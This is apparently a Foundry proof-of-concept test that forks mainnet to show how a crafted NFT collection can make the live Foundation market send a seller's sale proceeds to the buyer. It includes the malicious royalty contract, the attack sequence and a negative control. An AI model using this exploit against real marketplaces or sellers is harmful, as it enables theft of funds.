// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address msgSender) external;
    function deal(address who, uint256 newBalance) external;
    function envString(string calldata name) external view returns (string memory);
}

interface IGetRoyalties {
    function getRoyalties(uint256 tokenId)
        external
        view
        returns (address payable[] memory recipients, uint256[] memory royaltiesInBasisPoints);
}

interface ITokenCreator {
    function tokenCreator(uint256 tokenId) external view returns (address payable);
}

interface INFTMarketLike {
    function setBuyPrice(address nftContract, uint256 tokenId, uint256 price) external;
    function buyV2(address nftContract, uint256 tokenId, uint256 maxPrice, address payable referrer) external payable;
    function getBuyPrice(address nftContract, uint256 tokenId) external view returns (address seller, uint256 price);
    function getMarketUtilsAddress() external view returns (address);
    function getFethAddress() external view returns (address);
}

interface IRoyaltyRegistryLike {
    function overrideAllowed(address tokenAddress) external view returns (bool);
    function setRoyaltyLookupAddress(address tokenAddress, address royaltyLookupAddress) external returns (bool);
    function getRoyaltyLookupAddress(address tokenAddress) external view returns (address);
}

/// @notice Minimal ERC721 exercising the deployed Foundation market at a fork block (no external libs).
contract MockERC721 {
    string public name = "Mock";
    string public symbol = "MOCK";
    mapping(uint256 => address) public ownerOf;
    mapping(address => mapping(uint256 => address)) public getApproved;
    mapping(address => mapping(address => bool)) public isApprovedForAll;
    mapping(uint256 => address payable) public _tokenCreator;
    uint256 public totalSupply;
    uint8 public royaltyMode; // 0 ordinary single creator, 1 malicious [attacker, seller] [10000,0]
    address public creator;
    address payable public maliciousFirst;
    mapping(uint256 => address payable) public sellerRecipient;

    constructor(address _creator, uint8 _mode, address payable _malFirst) {
        creator = _creator;
        royaltyMode = _mode;
        maliciousFirst = _malFirst;
    }

    function mint(address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == address(0), "minted");
        ownerOf[tokenId] = to;
        _tokenCreator[tokenId] = payable(creator);
        totalSupply++;
    }

    function setApprovalForAll(address operator, bool approved) external {
        isApprovedForAll[msg.sender][operator] = approved;
    }

    function approve(address to, uint256 tokenId) external {
        require(ownerOf[tokenId] == msg.sender, "not owner");
        getApproved[msg.sender][tokenId] = to;
    }

    function _isApprovedOrOwner(address spender, uint256 tokenId) internal view returns (bool) {
        address o = ownerOf[tokenId];
        return spender == o || getApproved[o][tokenId] == spender || isApprovedForAll[o][spender];
    }

    function transferFrom(address from, address to, uint256 tokenId) public {
        require(ownerOf[tokenId] == from, "wrong from");
        require(_isApprovedOrOwner(msg.sender, tokenId), "not approved");
        ownerOf[tokenId] = to;
        delete getApproved[from][tokenId];
    }

    function safeTransferFrom(address from, address to, uint256 tokenId) external {
        transferFrom(from, to, tokenId);
    }

    function safeTransferFrom(address from, address to, uint256 tokenId, bytes calldata) external {
        transferFrom(from, to, tokenId);
    }

    function balanceOf(address a) external view returns (uint256) {
        return a == ownerOf[1] ? 1 : 0;
    }

    function tokenCreator(uint256 tokenId) external view returns (address payable) {
        return _tokenCreator[tokenId];
    }

    function getRoyalties(uint256 tokenId)
        external
        view
        returns (address payable[] memory recipients, uint256[] memory bps)
    {
        if (royaltyMode == 0) {
            recipients = new address payable[](1);
            recipients[0] = payable(creator);
            bps = new uint256[](1);
            bps[0] = 1000;
        } else {
            recipients = new address payable[](2);
            recipients[0] = maliciousFirst;
            recipients[1] = sellerRecipient[tokenId];
            bps = new uint256[](2);
            bps[0] = 10000;
            bps[1] = 0;
        }
    }

    function setSellerRecipient(uint256 tokenId, address payable seller) external {
        sellerRecipient[tokenId] = seller;
    }

    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x80ac58cd || interfaceId == 0x01ffc9a7
            || interfaceId == type(IGetRoyalties).interfaceId || interfaceId == type(ITokenCreator).interfaceId;
    }
}

contract FoundationFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CONSOLE = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant MARKET = 0xcDA72070E455bb31C7690a170224Ce43623d0B6f;
    address constant MARKET_UTILS = 0xB6D575c22872621F8C99ad5384E818Be22454af3;
    address constant MARKET_IMPL = 0x60D0A9f06B4cd5ac1CC3824F7Dad156693dBD328;
    address constant REGISTRY = 0xaD2184FB5DBcfC05d8f056542fB25b04fa32A95D;
    address constant FND_NFT721 = 0x3B3ee1931Dc30C1957379FAc9aba94D1C48a5405;
    address payable constant ATTACKER = payable(address(0xA11CE));
    address payable constant SELLER = payable(address(0xBEEF));
    address payable constant CREATOR = payable(address(0xCAFE));

    uint256 constant PIN = 26739869;

    function _log(string memory s) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function _logUint(string memory key, uint256 v) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,uint256)", key, v));
        ok;
    }

    function _logAddr(string memory key, address a) internal view {
        (bool ok, ) = CONSOLE.staticcall(abi.encodeWithSignature("log(string,address)", key, a));
        ok;
    }

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_FORK_RPC"), PIN);
    }

    function test_fresh_pin_h02_and_registry_gate() public {
        _logUint("pin_block", block.number);
        _logUint("pin_timestamp", block.timestamp);
        _logUint("market_code_len", MARKET.code.length);
        _logUint("market_utils_code_len", MARKET_UTILS.code.length);
        _logUint("market_impl_code_len", MARKET_IMPL.code.length);
        _logAddr("market_utils_getter", INFTMarketLike(MARKET).getMarketUtilsAddress());
        _logAddr("feth", INFTMarketLike(MARKET).getFethAddress());
        require(INFTMarketLike(MARKET).getMarketUtilsAddress() == MARKET_UTILS, "utils changed");
        require(INFTMarketLike(MARKET).getFethAddress() == 0x49128CF8ABE9071ee24540a296b5DED3F9D50443, "feth changed");

        // Permissioned royalty registry: attacker cannot hijack an existing Foundation collection.
        IRoyaltyRegistryLike reg = IRoyaltyRegistryLike(REGISTRY);
        bool allowedExisting = reg.overrideAllowed(FND_NFT721);
        _logUint("registry_override_allowed_existing_false_0", allowedExisting ? 1 : 0);
        require(!allowedExisting, "override unexpectedly allowed");

        // Malicious collection: getRoyalties returns [attacker, seller] with bps [10000,0].
        uint256 g0 = gasleft();
        MockERC721 nft = new MockERC721(ATTACKER, 1, ATTACKER);
        uint256 gDeploy = g0 - gasleft();
        _logUint("gas_deploy_mock", gDeploy);
        nft.setSellerRecipient(1, SELLER);
        nft.mint(SELLER, 1);
        _logAddr("nft_owner_after_mint", nft.ownerOf(1));

        // Attacker cannot set a royalty override for an existing collection (Permission denied).
        vm.prank(ATTACKER);
        (bool overrideOk, ) = REGISTRY.call(
            abi.encodeWithSignature(
                "setRoyaltyLookupAddress(address,address)", FND_NFT721, address(nft)
            )
        );
        _logUint("attacker_set_override_success_0", overrideOk ? 1 : 0);
        require(!overrideOk, "attacker set royalty override unexpectedly");

        // Victim lists the NFT (this is the victim action that cannot be forced by the attacker).
        vm.prank(SELLER);
        nft.setApprovalForAll(MARKET, true);
        uint256 g1 = gasleft();
        vm.prank(SELLER);
        INFTMarketLike(MARKET).setBuyPrice(address(nft), 1, 1 ether);
        _logUint("gas_set_buy_price", g1 - gasleft());
        (address listedSeller, uint256 listedPrice) = INFTMarketLike(MARKET).getBuyPrice(address(nft), 1);
        _logAddr("listed_seller", listedSeller);
        _logUint("listed_price_wei", listedPrice);
        require(listedSeller == SELLER && listedPrice == 1 ether, "listing mismatch");

        uint256 sellerBefore = SELLER.balance;
        vm.deal(ATTACKER, 1 ether);
        uint256 attackerBefore = ATTACKER.balance;
        uint256 g2 = gasleft();
        vm.prank(ATTACKER);
        INFTMarketLike(MARKET).buyV2{value: 1 ether}(address(nft), 1, 1 ether, payable(address(0)));
        _logUint("gas_buy_v2", g2 - gasleft());
        _logUint("seller_delta_wei", SELLER.balance - sellerBefore);
        _logUint("attacker_delta_wei", ATTACKER.balance - attackerBefore);
        _logUint("attacker_owns_nft", nft.ownerOf(1) == ATTACKER ? 1 : 0);
        require(SELLER.balance - sellerBefore == 0, "seller got proceeds");
        require(ATTACKER.balance - attackerBefore == 0, "attacker delta nonzero");
        require(nft.ownerOf(1) == ATTACKER, "attacker does not own nft");
    }

    function test_negative_control_honest_royalty_pays_seller() public {
        // Mode 0: single creator recipient, seller is not a recipient -> seller gets 90%.
        MockERC721 nft = new MockERC721(CREATOR, 0, payable(address(0)));
        nft.mint(SELLER, 1);
        vm.prank(SELLER);
        nft.setApprovalForAll(MARKET, true);
        vm.prank(SELLER);
        INFTMarketLike(MARKET).setBuyPrice(address(nft), 1, 1 ether);
        uint256 sellerBefore = SELLER.balance;
        uint256 creatorBefore = CREATOR.balance;
        vm.deal(ATTACKER, 1 ether);
        vm.prank(ATTACKER);
        INFTMarketLike(MARKET).buyV2{value: 1 ether}(address(nft), 1, 1 ether, payable(address(0)));
        _logUint("neg_seller_delta_wei", SELLER.balance - sellerBefore);
        _logUint("neg_creator_delta_wei", CREATOR.balance - creatorBefore);
        require(SELLER.balance - sellerBefore == 0.9 ether, "seller should get 90%");
        require(CREATOR.balance - creatorBefore == 0.1 ether, "creator should get 10%");
    }
}
